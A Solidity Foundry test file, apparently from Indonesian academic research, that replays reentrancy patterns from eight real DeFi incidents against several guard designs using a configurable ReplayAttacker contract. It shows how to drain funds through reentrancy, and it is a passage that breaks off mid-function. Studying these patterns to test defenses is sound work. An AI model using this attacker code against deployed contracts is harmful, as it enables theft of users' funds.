// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import "forge-std/Test.sol";
import "../src/UnoptimizedBridge.sol";
import "../src/BridgeStaticOnly.sol";
import "../src/VictimBridge.sol";
import "../src/MonitorMock.sol";
import "../src/LightweightBridge.sol";
import "../src/ViewGuardedBridge.sol";
import "../src/SharedLockBridge.sol";
import "../src/LockHub.sol";
import "../src/PeerVault.sol";

/// @dev Parameter pola serangan — dipakai bersama oleh test dan ReplayAttacker
///      agar pemanggilan configure() cukup 4 argumen (hindari stack-too-deep).
struct AttackParams {
    uint8 mode;
    uint96 amt;
    uint256 depth;
    bool bubble;
    bool drain;
    uint256 modal;
}

/**
 * @title ReplayAttacker
 * @dev Penyerang generik untuk REPLAY POLA SERANGAN YANG DITURUNKAN DARI
 *      INSIDEN NYATA (lihat IncidentReplayTest). Satu kontrak melayani semua
 *      pola via `mode`, dan semua tier guard via low-level call (variant 0
 *      memakai ABI uint256, varian 1-5 memakai uint96).
 *
 * Mode:
 *   1 M_SINGLE      — reenter withdraw (The DAO 2016: bubble; Cream 2021: swallow)
 *   2 M_DEPOSIT_RE  — reenter deposit selama callback (Grim Finance 2021)
 *   3 M_SWAP_RE     — reenter swap selama callback (Akropolis 2020)
 *   4 M_SPRAY       — deposit + swap selama callback (Sentiment 2023)
 *   5 M_PEER_WD     — reenter PEER.withdraw (Lendf.me 2020, lintas kontrak)
 *   6 M_PEER_HOOK   — hook deposit lalu PEER.withdraw (Orbit Bridge 2023)
 *   7 M_OBSERVE     — amati view bridge + sinkronkan ke peer (Curve/Vyper 2023,
 *                     read-only reentrancy)
 */
contract ReplayAttacker {
    uint8 public constant M_SINGLE = 1;
    uint8 public constant M_DEPOSIT_RE = 2;
    uint8 public constant M_SWAP_RE = 3;
    uint8 public constant M_SPRAY = 4;
    uint8 public constant M_PEER_WD = 5;
    uint8 public constant M_PEER_HOOK = 6;
    uint8 public constant M_OBSERVE = 7;

    address payable public target;
    address public peer;
    uint8 public variant;
    uint8 public mode;
    uint96 public amt;
    uint256 public maxDepth;
    bool public bubble;
    bool public drainAfter;

    bool public armed;       // sekali-baca untuk mode observasi
    bool public noCallback;  // fase drain: abaikan callback
    uint256 public depth;

    // ---- hasil pengamatan ----
    bool public reentryTried;
    bool public reentryOk;
    bool public outerOk;
    bool public depOk;
    bool public swapOk;
    bool public peerDepOk;
    bool public peerWdOk;
    bool public observeOk;
    bool public syncOk;
    uint256 public observed;
    uint256 public reentryCount;
    uint256 public gasAttack;

    int256 private _start;

    function configure(
        address payable _target,
        address _peer,
        uint8 _variant,
        AttackParams calldata p
    ) external {
        target = _target;
        peer = _peer;
        variant = _variant;
        mode = p.mode;
        amt = p.amt;
        maxDepth = p.depth;
        bubble = p.bubble;
        drainAfter = p.drain;
        armed = false;
        noCallback = false;
        depth = 0;
        reentryTried = false;
        reentryOk = false;
        outerOk = false;
        depOk = false;
        swapOk = false;
        peerDepOk = false;
        peerWdOk = false;
        observeOk = false;
        syncOk = false;
        observed = 0;
        reentryCount = 0;
        gasAttack = 0;
    }

    /// @notice Keuntungan sejak awal runAttack (modal persis = msg.value).
    function profit() external view returns (int256) {
        return int256(address(this).balance) - _start;
    }

    function runAttack() external payable {
        _start = int256(address(this).balance); // termasuk msg.value

        // 1. Setor modal sesuai pola serangan
        if (mode == M_OBSERVE) {
            _bridgeDeposit(2 ether);
        } else {
            _bridgeDeposit(amt);
            if (mode == M_PEER_WD || mode == M_PEER_HOOK) {
                (bool okp, ) = peer.call{value: 1 ether}(abi.encodeWithSignature("deposit()"));
                require(okp, "peer deposit gagal");
            }
        }

        // 2. Panggilan top-level yang diukur gas-nya
        if (mode == M_OBSERVE) armed = true;
        uint256 g0 = gasleft();
        (bool ok, ) = target.call(_wdCalldata(amt));
        outerOk = ok;
        gasAttack = g0 - gasleft();
        if (mode == M_OBSERVE) armed = false;

        // 3. Fase drain pasca-serangan (tanpa callback agar bersih)
        if (drainAfter) {
            noCallback = true;
            _drain();
            noCallback = false;
        }
    }

    function _bridgeDeposit(uint256 value) internal {
        (bool ok, ) = target.call{value: value}(abi.encodeWithSignature("deposit()"));
        require(ok, "deposit bridge gagal");
    }

    function _wdCalldata(uint96 a) internal view returns (bytes memory) {
        if (variant == 0) return abi.encodeWithSignature("withdraw(uint256)", uint256(a));
        return abi.encodeWithSignature("withdraw(uint96)", a);
    }

    function _drain() internal {
        uint256 guard = 0;
        while (address(target).balance >= amt && guard < 64) {
            (bool ok, ) = target.call(_wdCalldata(amt));
            if (!ok) break;
            guard++;
        }
    }

    receive() external payable {
        if (noCallback) return;

        if (mode == M_SINGLE) {
            _reenterWithdraw();
        } else if (mode == M_DEPOSIT_RE) {
            _reenterDeposit();
        } else if (mode == M_SWAP_RE) {
            _reenterSwap();
        } else if (mode == M_SPRAY) {
            _reenterDeposit();
            _reenterSwap();
        } else if (mode == M_PEER_WD) {
            _reenterPeerWithdraw();
        } else if (mode == M_PEER_HOOK) {
            _reenterPeerDeposit();
            _reenterPeerWithdraw();
        } else if (mode == M_OBSERVE) {
            if (armed) {
                armed = false;
                _observe();
                _peerSync();
            }
        }
    }

    function _reenterWithdraw() internal {
        reentryTried = true;
        if (depth >= maxDepth) return;
        depth++;
        reentryCount++;
        if (bubble) {
            // Gaya The DAO (2016): revert BUBBLE ke atas (tidak ditelan)
            UnoptimizedBridge(target).withdraw(uint256(amt));
            reentryOk = true;
        } else {
            (bool ok, ) = target.call(_wdCalldata(amt));
            if (ok) reentryOk = true;
        }
        depth--;
    }

    function _reenterDeposit() internal {
        (bool ok, ) = target.call{value: 0.1 ether}(abi.encodeWithSignature("deposit()"));
        if (ok) depOk = true;
    }

    function _reenterSwap() internal {
        bytes memory data = variant == 0
            ? abi.encodeWithSignature("swapETHForTokens()")
            : abi.encodeWithSignature("swapETHForTokens(uint96)", uint96(0));
        (bool ok, ) = target.call{value: 0.01 ether}(data);
        if (ok) swapOk = true;
    }

    function _reenterPeerDeposit() internal {
        (bool ok, ) = peer.call{value: 0.1 ether}(abi.encodeWithSignature("deposit()"));
        if (ok) peerDepOk = true;
    }

    function _reenterPeerWithdraw() internal {
        reentryTried = true;
        if (depth >= maxDepth) return;
        depth++;
        (bool ok, ) = peer.call(abi.encodeWithSignature("withdraw(uint256)", uint256(amt)));
        if (ok) {
            reentryOk = true;
            peerWdOk = true;
        }
        depth--;
    }

    /// @dev Amati view bridge selama jendela callback (read-only reentrancy).
    function _observe() internal {
        bytes memory data;
        if (variant == 0) {
            data = abi.encodeWithSignature("balances(address)", address(this));
        } else if (variant == 5) {
            // View-guarded bridge: satu-satunya getter yang dijaga kunci
            data = abi.encodeWithSignature("balanceOf(address)", address(this));
        } else {
            data = abi.encodeWithSignature("userBalances(address)", address(this));
        }

        (bool ok, bytes memory ret) = target.staticcall(data);
        if (!ok) return; // view gagal (ViewLocked) → observeOk tetap false
        observeOk = true;
        if (variant == 0) {
            observed = abi.decode(ret, (uint256));
        } else if (variant == 5) {
            observed = abi.decode(ret, (uint96));
        } else {
            (, uint96 b) = abi.decode(ret, (address, uint96));
            observed = b;
        }
    }

    /// @dev Kontrak dependen (peer) membaca view bridge sendiri selama callback.
    function _peerSync() internal {
        (bool ok, ) = peer.call(abi.encodeWithSignature("syncFrom(address)", address(this)));
        syncOk = ok;
    }
}

/// @dev Anggota LockHub yang bisa mengunci/membuka kunci atas perintah test.
contract HubUser {
    LockHub public immutable hub;

    constructor(address _hub) {
        hub = LockHub(_hub);
    }

    function acquire() external {
        hub.enter();
    }

    function release() external {
        hub.exit();
    }

    /**
     * @dev Satu SIKLUS kunci dalam SATU transaksi: enter → cek isLocked →
     *      enter kedua (harus AlreadyLocked) → exit → cek isLocked.
     *
     *      Mengapa dibungkus satu panggilan: TSTORE/TLOAD (EIP-1153) hanya
     *      hidup selama transaksi yang menulisnya. Dalam `forge test` biasa
     *      seluruh panggilan tes berada di satu transaksi, tetapi dengan
     *      `forge test --isolate` setiap panggilan top-level dari tes menjadi
     *      transaksi terpisah — maka penulisan DAN pembacaan kunci harus berada
     *      dalam satu panggilan, sama seperti satu transaksi bridge sungguhan.
     */
    function probeLockCycle()
        external
        returns (bool lockedAfterAcquire, bytes4 secondEnterErr, bool unlockedAfterRelease)
    {
        hub.enter();
        lockedAfterAcquire = hub.isLocked();

        try hub.enter() {
            secondEnterErr = bytes4(0);
        } catch (bytes memory err) {
            if (err.length >= 4) {
                assembly {
                    secondEnterErr := mload(add(err, 32))
                }
            }
        }

        hub.exit();
        unlockedAfterRelease = hub.isLocked();
    }
}

/**
 * @dev Probe view-guard — menjalankan "kunci → view REVERT → lepas → view pulih"
 *      dalam SATU transaksi (alasan yang sama dengan HubUser.probeLockCycle:
 *      transient storage tidak boleh lintas transaksi).
 */
contract ViewGuardProbe {
    function run(ViewGuardedBridge b, HubUser user, address account)
        external
        returns (
            bool balanceReverts,
            bytes4 balanceErr,
            bool totalReverts,
            bytes4 totalErr,
            uint96 balanceAfterRelease
        )
    {
        user.acquire(); // kunci dipegang (frame yang sama)

        try b.balanceOf(account) returns (uint96) {
            balanceReverts = false;
        } catch (bytes memory err) {
            balanceReverts = true;
            if (err.length >= 4) {
                assembly {
                    balanceErr := mload(add(err, 32))
                }
            }
        }

        try b.totalAssets() returns (uint256) {
            totalReverts = false;
        } catch (bytes memory err) {
            totalReverts = true;
            if (err.length >= 4) {
                assembly {
                    totalErr := mload(add(err, 32))
                }
            }
        }

        user.release();
        balanceAfterRelease = b.balanceOf(account);
    }
}

/**
 * @title IncidentReplayTest
 * @dev REPLAY INSIDEN — jawaban atas pertanyaan reviewer SINTA 1:
 *      "apakah benchmark sintetis mewakili serangan nyata?"
 *
 *  Metode (label jujur): REPLAY POLA SERANGAN YANG DITURUNKAN DARI INSIDEN
 *  NYATA — bukan menyalin tx hash mainnet. Delapan insiden DeFi/kontrak
 *  dipetakan ke 4 kelas reentrancy lalu dijalankan terhadap 4 tier arsitektur
 *  (Tier A-D, sesuai fokus 4-tier penelitian ini):
 *
 *  | #  | Insiden (kelas)                        | Rantai     | Pola turunan              |
 *  |----|----------------------------------------|------------|---------------------------|
 *  | 01 | The DAO (2016) — single                | Ethereum   | withdraw rekursif (bubble)|
 *  | 02 | Cream Finance (2021) — single          | Ethereum   | loop withdraw swallow     |
 *  | 03 | Grim Finance (2021) — cross-function   | Fantom     | reenter deposit           |
 *  | 04 | Akropolis (2020) — cross-function      | Ethereum   | reenter swap              |
 *  | 05 | Sentiment (2023) — cross-function      | Arbitrum   | spray deposit+swap        |
 *  | 06 | Lendf.me (2020) — cross-contract       | Ethereum   | reenter peer.withdraw     |
 *  | 07 | Orbit Bridge (2023) — cross-contract   | Ethereum   | hook deposit + peer wd    |
 *  | 08 | Curve/Vyper (2023) — read-only         | Ethereum   | amati view basi → peer    |
 *
 *  Jalur replay DI BLOK INSIDEN (tanpa menambah tes): suite dijalankan ulang
 *  dengan `--fork-url <RPC archive> --fork-block-number <blok insiden>` lewat
 *  scripts/replay_blok_insiden.ps1 — timestamp/chainid/rantai di-assert oleh
 *  env REPLAY_TS/REPLAY_BLOK/REPLAY_CHAINID, timestamp blok diverifikasi
 *  on-chain, dan provenance korban dicek `cast code <korban> --block <blok>`
 *  != 0x. (Arbitrum: opcode NUMBER = blok L1, jadi identitas blok L2 di-assert
 *  lewat timestamp detik-persis — lihat catatan di _logForkContext.)
 *
 *  Tier arsitektur (4 kolom — matriks 8 x 4 = 32 sel):
 *   Tier A TanpaGuard (UnoptimizedBridge)   Tier C EWS-monitor (VictimBridge + MonitorMock)
 *   Tier B CEI statis (BridgeStaticOnly)    Tier D TSTORE inline (LightweightBridge)
 *
 *  Pembanding non-tier (SSTORE-guard, shared-lock, view-guard + LockHub) tetap
 *  berada di repo sebagai pembanding (OZGuardComparison & unit LockHub/ViewGuard)
 *  tetapi TIDAK dimasukkan ke matriks replay — fokus penelitian 4 tier.
 *
 *  Kurasi pola memakai dataset Qian et al. (2023, arXiv:2309.02391;
 *  github.com/Messi-Q/DeFi-Protocol) sebagai sumber kontrak protokol DeFi
 *  per kategori (Lending, DEX, Aggregator, Derivative, Portfolio).
 */
contract IncidentReplayTest is Test {
    // mode (harus sama dengan ReplayAttacker)
    uint8 internal constant M_SINGLE = 1;
    uint8 internal constant M_DEPOSIT_RE = 2;
    uint8 internal constant M_SWAP_RE = 3;
    uint8 internal constant M_SPRAY = 4;
    uint8 internal constant M_PEER_WD = 5;
    uint8 internal constant M_PEER_HOOK = 6;
    uint8 internal constant M_OBSERVE = 7;

    struct R {
        uint256 gasUsed;
        int256 profit;
        uint256 preBalance;    // saldo alamat deploy SEBELUM funding (fork: bisa ada dust mainnet)
        uint256 bridgeBefore;
        uint256 bridgeAfter;
        int256 peerDrained;
        bool outerOk;
        bool reentryTried;
        bool reentryOk;
        bool depOk;
        bool swapOk;
        bool peerDepOk;
        bool peerWdOk;
        bool observeOk;
        bool syncOk;
        uint256 observed;
        uint256 fresh;
        uint256 peerCredit;
    }

    address internal u1 = address(0xA11CE);
    address internal u2 = address(0xB0B);

    // =========================================================
    // UNIT: LockHub + view-guard (pembanding non-tier, di luar matriks)
    // =========================================================
    function test_LockHub_Semantics() public {
        LockHub hub = new LockHub();
        HubUser user = new HubUser(address(hub));

        // Non-member ditolak (panggilan tunggal — tidak ada state transient
        // yang dibaca setelahnya, aman untuk isolate)
        vm.expectRevert(LockHub.NotMember.selector);
        hub.enter();

        hub.addMember(address(user));

        // Seluruh siklus kunci dalam SATU transaksi (TSTORE EIP-1153 tidak
        // boleh lintas transaksi — lihat catatan HubUser.probeLockCycle)
        (bool lockedAfterAcquire, bytes4 secondEnterErr, bool unlockedAfterRelease) = user.probeLockCycle();
        assertTrue(lockedAfterAcquire, "kunci terkunci setelah enter anggota");
        assertEq(bytes32(secondEnterErr), bytes32(LockHub.AlreadyLocked.selector), "enter kedua harus AlreadyLocked");
        assertFalse(unlockedAfterRelease, "kunci bebas setelah exit");
    }

    function test_ViewGuard_BalanceOf_RevertsWhenLocked() public {
        LockHub hub = new LockHub();
        ViewGuardedBridge b = new ViewGuardedBridge(address(hub));
        HubUser user = new HubUser(address(hub));
        hub.addMember(address(b));
        hub.addMember(address(user));

        vm.deal(address(this), 10 ether);
        b.deposit{value: 2 ether}();
        assertEq(b.balanceOf(address(this)), 2 ether, "view bebas saat kunci lepas");

        // "Kunci → view REVERT (ViewLocked) → lepas → view pulih" dijalankan
        // dalam SATU transaksi oleh probe (TSTORE EIP-1153 per-transaksi)
        (bool balReverts, bytes4 balErr, bool totReverts, bytes4 totErr, uint96 balAfter) = new ViewGuardProbe().run(
            b, user, address(this)
        );

        assertTrue(balReverts, "balanceOf REVERT saat kunci terpegang");
        assertEq(bytes32(balErr), bytes32(ViewGuardedBridge.ViewLocked.selector), "balanceOf: error ViewLocked");
        assertTrue(totReverts, "totalAssets REVERT saat kunci terpegang");
        assertEq(bytes32(totErr), bytes32(ViewGuardedBridge.ViewLocked.selector), "totalAssets: error ViewLocked");
        assertEq(balAfter, 2 ether, "view pulih setelah kunci lepas");
    }

    // =========================================================
    // 01. THE DAO (2016) — single-function recursive withdraw
    // =========================================================
    function test_Incident01_TheDAO2016_SingleFunction() public {
        _logHeader("01 The DAO (2016)", "single-function");
        for (uint8 v = 0; v < 4; v++) {
            R memory r = _runScenario(1, v);
            _logRow(1, v, r);
            if (v == 0) {
                assertTrue(r.outerOk, "Tier A: serangan luar berhasil");
                assertTrue(r.reentryTried && r.reentryOk, "Tier A: reentry bubble berhasil");
                assertEq(r.bridgeAfter, r.preBalance, "Tier A: bridge terkuras total (pola The DAO)");
                assertEq(r.profit, int256(10 ether), "Tier A: penyerang mengambil dana korban");
            } else {
                assertTrue(r.outerOk, "tier terproteksi tetap memproses withdraw sah");
                assertTrue(r.reentryTried, "reentry DICOBA pada semua tier");
                assertFalse(r.reentryOk, "guard harus memblokir reentry");
                assertEq(r.bridgeAfter, r.preBalance + 10 ether, "dana korban utuh");
                assertEq(r.profit, 0, "tanpa keuntungan");
            }
        }
    }

    // =========================================================
    // 02. CREAM FINANCE (2021) — single-function loop (swallow)
    // =========================================================
    function test_Incident02_CreamFinance2021_SingleFunction() public {
        _logHeader("02 Cream Finance (2021)", "single-function");
        for (uint8 v = 0; v < 4; v++) {
            R memory r = _runScenario(2, v);
            _logRow(2, v, r);
            if (v == 0) {
                assertTrue(r.reentryTried && r.reentryOk, "Tier A: loop reentry berjalan");
                assertEq(r.bridgeAfter, r.preBalance, "Tier A: bridge terkuras oleh loop");
                assertEq(r.profit, int256(10 ether), "Tier A: profit = dana korban");
            } else {
                assertTrue(r.reentryTried, "reentry dicoba");
                assertFalse(r.reentryOk, "guard memblokir loop reentry");
                assertEq(r.bridgeAfter, r.preBalance + 10 ether, "dana korban utuh");
                assertEq(r.profit, 0, "tanpa keuntungan");
            }
        }
    }

    // =========================================================
    // 03. GRIM FINANCE (2021) — cross-function: reenter deposit
    // =========================================================
    function test_Incident03_GrimFinance2021_CrossFunctionDeposit() public {
        _logHeader("03 Grim Finance (2021)", "cross-function");
        for (uint8 v = 0; v < 4; v++) {
            R memory r = _runScenario(3, v);
            _logRow(3, v, r);
            // Deposit selama callback diizinkan SEMUA tier: guard mengekstrak
            // nilai, bukan memblokir semua panggilan — dan dananya milik
            // penyerang sendiri sehingga kerugian bridge = 0.
            assertTrue(r.depOk, "reentry deposit diizinkan semua tier");
            assertLe(r.profit, int256(0), "tidak ada keuntungan bagi penyerang");
            assertGe(r.bridgeAfter, r.preBalance + 10 ether, "dana korban utuh (justru bertambah)");
        }
    }

    // =========================================================
    // 04. AKROPOLIS (2020) — cross-function: reenter swap
    // =========================================================
    function test_Incident04_Akropolis2020_CrossFunctionSwap() public {
        _logHeader("04 Akropolis (2020)", "cross-function");
        for (uint8 v = 0; v < 4; v++) {
            R memory r = _runScenario(4, v);
            _logRow(4, v, r);
            if (v <= 1) {
                // Tier A tanpa guard, Tier B CEI per-fungsi:
                // swap tidak dikunci → jendela callback tetap terbuka
                assertTrue(r.swapOk, "tanpa kunci kontrak: reentry swap lolos");
            } else {
                // Tier C (callDepth monitor) & Tier D (TSTORE): kunci satu
                // tingkat kontrak mengunci seluruh fungsi
                assertFalse(r.swapOk, "kunci kontrak: reentry swap diblokir");
            }
            assertLe(r.profit, int256(0), "tidak ada keuntungan moneter");
            assertGe(r.bridgeAfter, r.preBalance + 10 ether, "dana korban utuh");
        }
    }

    // =========================================================
    // 05. SENTIMENT (2024) — cross-function spray deposit + swap
    // =========================================================
    function test_Incident05_Sentiment2023_CrossFunctionSpray() public {
        _logHeader("05 Sentiment (2023)", "cross-function");
        for (uint8 v = 0; v < 4; v++) {
            R memory r = _runScenario(5, v);
            _logRow(5, v, r);
            assertTrue(r.depOk, "deposit reentry diizinkan semua tier");
            if (v <= 1) {
                assertTrue(r.swapOk, "swap reentry lolos tanpa kunci kontrak (Tier A/B)");
            } else {
                assertFalse(r.swapOk, "swap reentry diblokir kunci kontrak (Tier C/D)");
            }
            assertLe(r.profit, int256(0), "tidak ada keuntungan moneter");
            assertGe(r.bridgeAfter, r.preBalance + 10 ether, "dana korban utuh");
        }
    }

    // =========================================================
    // 06. LENDF.ME (2020) — cross-contract: reenter peer.withdraw
    // =========================================================
    function test_Incident06_Lendfme2020_CrossContract() public {
        _logHeader("06 Lendf.me (2020)", "cross-contract");
        for (uint8 v = 0; v < 4; v++) {
            R memory r = _runScenario(6, v);
            _logRow(6, v, r);
            // TEMUAN JUJUR (semua 4 tier): guard per-kontrak pada bridge
            // TIDAK menyeberang ke peer → kelas lintas-kontrak tidak ditutup
            // oleh tier mana pun (rujukan: Xue et al. 2020; BAB 6.4.2).
            assertTrue(r.peerWdOk, "guard per-kontrak tidak melindungi peer (semua tier)");
            assertGe(r.peerDrained, int256(2 ether), "peer overdraw >= 1 ETH di atas kredit");
            assertGt(r.profit, 0, "penyerang untung dari peer");
            assertEq(r.bridgeAfter, r.preBalance + 10 ether, "jembatan hanya kehilangan deposit penyerang");
        }
    }

    // =========================================================
    // 07. ORBIT BRIDGE (2022) — cross-contract hook deposit + withdraw
    // =========================================================
    function test_Incident07_OrbitBridge2023_CrossContractHook() public {
        _logHeader("07 Orbit Bridge (2023)", "cross-contract");
        for (uint8 v = 0; v < 4; v++) {
            R memory r = _runScenario(7, v);
            _logRow(7, v, r);
            // Hook deposit (panggilan benign lintas kontrak) diizinkan semua tier
            assertTrue(r.peerDepOk, "hook deposit lintas kontrak diizinkan semua tier");
            // TEMUAN JUJUR (semua 4 tier): withdraw peer lolos — tidak ada
            // tier yang kuncinya menyeberang ke kontrak lain (BAB 6.4.2).
            assertTrue(r.peerWdOk, "guard per-kontrak: withdraw peer lolos (semua tier)");
            assertGt(r.peerDrained, 0, "peer mengalami overdraw");
            assertGt(r.profit, 0, "penyerang untung");
            assertEq(r.bridgeAfter, r.preBalance + 10 ether, "dana korban utuh");
        }
    }

    // =========================================================
    // 08. CURVE/VYPER (2023) — read-only: amati nilai basi → peer
    // =========================================================
    function test_Incident08_CurveVyper2023_ReadOnly() public {
        _logHeader("08 Curve/Vyper (2023)", "read-only");
        for (uint8 v = 0; v < 4; v++) {
            R memory r = _runScenario(8, v);
            _logRow(8, v, r);
            console.log(
                string.concat(
                    "   observed=", vm.toString(r.observed),
                    " fresh=", vm.toString(r.fresh),
                    " peerCredit=", vm.toString(r.peerCredit)
                )
            );
            if (v == 0) {
                // Tanpa CEI: state belum diperbarui saat callback → nilai BASI
                assertTrue(r.observeOk, "Tier A: observasi view during callback berhasil");
                assertEq(r.observed, 2 ether, "Tier A: nilai BASI (pre-efek) teramati");
                assertGt(r.observed, r.fresh, "Tier A: selisih basi vs segar");
                assertTrue(r.syncOk, "Tier A: kontrak dependen membaca nilai basi");
                assertEq(r.peerCredit, 2 ether, "Tier A: peer terkredit nilai basi");
                assertGt(r.peerCredit, r.fresh, "Tier A: over-kredit = kerugian read-only");
            } else {
                // Tier B/C/D memakai CEI: efek diterapkan sebelum interaksi →
                // tidak ada jendela basi. TEMUAN JUJUR: tidak ada tier yang
                // memblokir observasi view selama callback — kelas read-only
                // tidak ditutup oleh tier mana pun (BAB 6.4.2).
                assertTrue(r.observeOk, "observasi berhasil (view tidak dikunci)");
                assertEq(r.observed, r.fresh, "CEI: nilai segar, tanpa jendela basi");
                assertTrue(r.syncOk, "kontrak dependen membaca nilai segar");
                assertEq(r.peerCredit, r.fresh, "kredit peer = sisa saldo sebenarnya");
            }
            assertLe(r.profit, int256(0), "tanpa keuntungan moneter");
        }
    }

    // =========================================================
    // VARIAN GUARD 4/5 — penutup kelas yang lolos keempat tier
    // (pembanding lintas kontrak/read-only; saran Bagian 6.4.2)
    // =========================================================
    function test_Incident06_SharedLockHub_ClosesCrossContract() public {
        _logHeader("06 Lendf.me (2020) + LockHub", "lintas kontrak");
        R memory r = _runScenario(6, 4);
        _logRow(6, 4, r);
        // Bridge memegang kunci BERSAMA selama callback → peer.withdraw
        // (juga anggota hub) ditolak AlreadyLocked sebelum transfer pertama.
        assertFalse(r.peerWdOk, "peer.withdraw DITOLAK kunci bersama");
        assertLe(r.peerDrained, int256(0), "peer tidak mengalami kerugian");
        assertEq(r.peerCredit, 1 ether, "kredit peer = setoran penyerang saja");
        assertLe(r.profit, int256(0), "penyerang tanpa keuntungan");
        assertEq(r.bridgeAfter, r.preBalance + 10 ether, "dana korban utuh");
    }

    function test_Incident07_SharedLockHub_ClosesCrossContractHook() public {
        _logHeader("07 Orbit Bridge (2023) + LockHub", "lintas kontrak");
        R memory r = _runScenario(7, 4);
        _logRow(7, 4, r);
        // Hook deposit benign tetap diizinkan (guard mengekstrak nilai, bukan
        // memblokir semua panggilan); withdraw peer yang menguras DITOLAK.
        assertTrue(r.peerDepOk, "hook deposit benign tetap lolos");
        assertFalse(r.peerWdOk, "peer.withdraw DITOLAK kunci bersama");
        assertLe(r.peerDrained, int256(0), "peer tidak mengalami kerugian");
        assertLe(r.profit, int256(0), "penyerang tanpa keuntungan");
        assertEq(r.bridgeAfter, r.preBalance + 10 ether, "dana korban utuh");
    }

    function test_Incident08_ViewGuard_BlocksReadOnlyObservation() public {
        _logHeader("08 Curve/Vyper (2023) + view-guard", "read-only");
        R memory r = _runScenario(8, 5);
        _logRow(8, 5, r);
        console.log(
            string.concat("   observed=", vm.toString(r.observed), " fresh=", vm.toString(r.fresh))
        );
        // View-guard: seluruh bacaan view REVERT selama kunci dipegang →
        // tidak ada nilai (basi maupun segar) yang bisa diamati pada jendela
        // callback; kontrak dependen menerima revert, bukan angka basi.
        assertFalse(r.observeOk, "observasi view DITOLAK (ViewLocked)");
        assertFalse(r.syncOk, "kontrak dependen tidak menerima nilai apa pun");
        assertEq(r.peerCredit, 0, "peer tidak terkredit dari bacaan selama callback");
        assertLe(r.profit, int256(0), "tanpa keuntungan moneter");
    }

    // =========================================================
    // MATRIKS RINGKAS — 8 insiden x 4 tier (sumber angka BAB4; 32 sel)
    // =========================================================
    function test_Matrix_8Insiden_x_4Tier() public {
        console.log("");
        console.log("=== REPLAY INSIDEN: 8 pola turunan insiden nyata x 4 tier (A-D) ===");
        console.log("kolom terakhir = gas panggilan serangan top-level");
        _logForkContext();
        for (uint8 inc = 1; inc <= 8; inc++) {
            for (uint8 v = 0; v < 4; v++) {
                R memory r = _runScenario(inc, v);
                console.log(
                    string.concat(_incName(inc), " | ", _vName(v), " | ", _status(inc, r)),
                    r.gasUsed
                );
            }
        }
        console.log("=== SELESAI (32 sel replay) ===");
    }

    /// @dev Bukti konteks replay-di-blok-insiden: aktif HANYA bila runner
    ///      (scripts/replay_blok_insiden.ps1) mengisi env REPLAY_INSIDEN —
    ///      pada run lokal default env kosong, keluaran & jumlah tes tidak
    ///      berubah. REPLAY_TS (timestamp detik-persis), REPLAY_BLOK, dan
    ///      REPLAY_CHAINID (opsional) di-assert agar fork benar-benar berada
    ///      di blok/waktu & rantai insiden yang diklaim.
    ///
    ///      Catatan Arbitrum (chainid 42161): opcode NUMBER di sana
    ///      mengembalikan perkiraan blok L1 Ethereum — bukan nomor blok L2
    ///      (perilaku resmi ArbOS; dokumentasi resmi Arbitrum "Block numbers
    ///      and time") — sehingga runner TIDAK mengisi REPLAY_BLOK di rantai
    ///      itu; identitas blok L2 di-assert lewat timestamp detik-persis
    ///      (REPLAY_TS) + chainid + provenance korban pada blok yang sama.
    ///
    ///      REPLAY_KORBAN (alamat korban asli) & REPLAY_KORBAN_KODE (keccak256
    ///      bytecode korban, dihitung runner dengan `cast keccak`) di-assert di
    ///      DALAM tes: bytecode korban asli harus ADA dan HASH-NYA COCOK pada
    ///      blok fork, lalu state-nya (panjang kode + saldo ETH) dicatat -
    ///      sehingga bukti "state rantai nyata terbaca" ikut tercatat di log
    ///      yang di-commit ke repositori, bukan hanya di konsol runner.
    ///      Env kosong pada run lokal -> assertion dilewati, jumlah tes tetap sama.
    function _logForkContext() internal {
        string memory ins = vm.envOr("REPLAY_INSIDEN", string(""));
        if (bytes(ins).length == 0) return;
        console.log("KONTEKS FORK :", ins);
        console.log("  block      :", block.number);
        console.log("  chainid    :", block.chainid);
        console.log("  timestamp  :", block.timestamp);
        uint256 expBlok = vm.envOr("REPLAY_BLOK", uint256(0));
        uint256 expTs = vm.envOr("REPLAY_TS", uint256(0));
        uint256 expChain = vm.envOr("REPLAY_CHAINID", uint256(0));
        if (expChain != 0) assertEq(block.chainid, expChain, "fork di chainid salah");
        if (expTs != 0) assertEq(block.timestamp, expTs, "fork tidak di waktu insiden");
        if (expBlok != 0) assertEq(block.number, expBlok, "fork tidak di blok insiden");

        // --- BUKTI KORBAN NYATA pada blok fork (state rantai terbaca) ---
        address korban = vm.envOr("REPLAY_KORBAN", address(0));
        if (korban != address(0)) {
            uint256 nByte = korban.code.length;
            console.log("  korban     :", korban);
            console.log("  kode korban:", nByte, "byte");
            console.log("  saldo ETH  :", korban.balance, "wei");
            assertTrue(nByte > 0, "bytecode korban KOSONG di blok fork");
            string memory expKode = vm.envOr("REPLAY_KORBAN_KODE", string(""));
            if (bytes(expKode).length > 0) {
                bytes32 got = keccak256(korban.code);
                console.log("  hash kode  :", vm.toString(got));
                assertEq(vm.toString(got), expKode, "hash bytecode korban TIDAK cocok");
            }
        }
    }

    // =========================================================
    // HELPERS
    // =========================================================
    function _runScenario(uint8 inc, uint8 v) internal returns (R memory r) {
        vm.deal(address(this), 100 ether);

        (address payable bridge, PeerVault peer) = _deployVariant(v);
        r.preBalance = address(bridge).balance;
        _fundBridge(bridge);

        (bool fundOk, ) = address(peer).call{value: 5 ether}("");
        assertTrue(fundOk, "peer funding gagal");

        ReplayAttacker atk = new ReplayAttacker();
        AttackParams memory p = _paramsFor(inc, v);
        atk.configure(bridge, address(peer), v, p);

        r.bridgeBefore = address(bridge).balance;
        uint256 peerBefore = address(peer).balance;

        atk.runAttack{value: p.modal}();

        // --- kumpulkan hasil ---
        r.gasUsed = atk.gasAttack();
        r.profit = atk.profit();
        r.bridgeAfter = address(bridge).balance;
        r.peerDrained = int256(peerBefore) - int256(address(peer).balance);
        r.outerOk = atk.outerOk();
        r.reentryTried = atk.reentryTried();
        r.reentryOk = atk.reentryOk();
        r.depOk = atk.depOk();
        r.swapOk = atk.swapOk();
        r.peerDepOk = atk.peerDepOk();
        r.peerWdOk = atk.peerWdOk();
        r.observeOk = atk.observeOk();
        r.syncOk = atk.syncOk();
        r.observed = atk.observed();
        r.fresh = _fresh(v, bridge, address(atk));
        r.peerCredit = peer.credit(address(atk));
    }

    /// @dev Deploy satu tier + peer. Tier C = VictimBridge + MonitorMock;
    ///      bridge WAJIB registerRecorder (tanpa itu seluruh catatan EWS revert).
    function _deployVariant(uint8 v)
        internal
